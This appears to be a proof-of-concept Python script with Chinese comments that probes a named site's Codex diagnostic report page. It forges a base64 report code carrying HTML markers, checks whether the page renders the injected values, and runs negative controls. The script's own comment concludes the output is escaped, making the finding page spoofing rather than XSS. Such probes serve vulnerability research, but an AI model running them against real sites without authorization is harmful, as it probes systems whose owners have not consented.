#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Codex 诊断页 l. 客户端自构造码 PoC
用法: python3 poc.py https://aishop.homes
判据: 200 + codex-report-table 中出现构造值; 畸形 base64 / 无 l. 前缀应为 404
"""
import base64, json, sys, time, urllib.request, ssl

UA = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36")
ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

def get(host, path):
    req = urllib.request.Request(host + path, headers={"User-Agent": UA, "Accept": "*/*"})
    try:
        with urllib.request.urlopen(req, timeout=25, context=ctx) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

def build_code(marker):
    obj = {
        "v": 1,                                   # 版本
        "s": "ok",                                # 状态
        "c": "<u>lc%s</u>" % marker,              # 错误码
        "st": "verify",                           # 失败步骤
        "p": "<b>%s</b>" % marker,                # 平台（渲染到「系统」列）
        "a": "x86_64",                            # 架构
        "r": "origin",                            # 安装路线
        "vb": None,                               # 安装前版本
        "va": "codex-cli 0.46.0",                 # 安装后版本
        "d": 1000,                                # 耗时 ms
        "t": int(time.time()),                    # 时间戳（秒）
        "rp": ["<u>lrp%s</u>" % marker],          # 已尝试修复
    }
    raw = json.dumps(obj, separators=(",", ":")).encode()
    return "l." + base64.urlsafe_b64encode(raw).decode().rstrip("=")

def main():
    host = (sys.argv[1] if len(sys.argv) > 1 else "https://aishop.homes").rstrip("/")
    # 关闭代理，直连（urllib 默认吃 http_proxy）
    urllib.request.install_opener(
        urllib.request.build_opener(urllib.request.ProxyHandler({})))

    # 0) 入口存在性
    st, body = get(host, "/codex/install.sh")
    print("[0] /codex/install.sh -> %s %dB" % (st, len(body)))
    if st != 200:
        print("    [!] 该站无 Codex 诊断页，本条不适用"); return

    marker = "k%s" % str(int(time.time()))[-5:]
    code = build_code(marker)

    # 1) 主判据
    st, body = get(host, "/codex/r/" + code)
    hit = ('codex-report-table' in body
           and "&lt;b&gt;%s&lt;/b&gt;" % marker in body
           and "&lt;u&gt;lrp%s&lt;/u&gt;" % marker in body)
    print("[1] GET /codex/r/%s... -> %s %dB" % (code[:16], st, len(body)))
    print("    渲染命中(表格+系统值+修复值): %s" % hit)
    print("    版本变化命中 codex-cli 0.46.0: %s" % ("codex-cli 0.46.0" in body))
    print("    注: 输出已 HTML 转义 → 页面伪造, 非 XSS")

    # 2) 阴性对照
    for label, path in [("畸形 base64", "/codex/r/l.!!!notbase64!!!"),
                        ("随机 8 位码", "/codex/r/7KQ2M9TP"),
                        ("缺 l. 前缀",  "/codex/r/" + code[2:])]:
        st2, b2 = get(host, path)
        print("[2] %-12s -> %s%s" % (label, st2,
              " (含「没有找到这个诊断码」)" if "没有找到这个诊断码" in b2 else ""))

if __name__ == "__main__":
    main()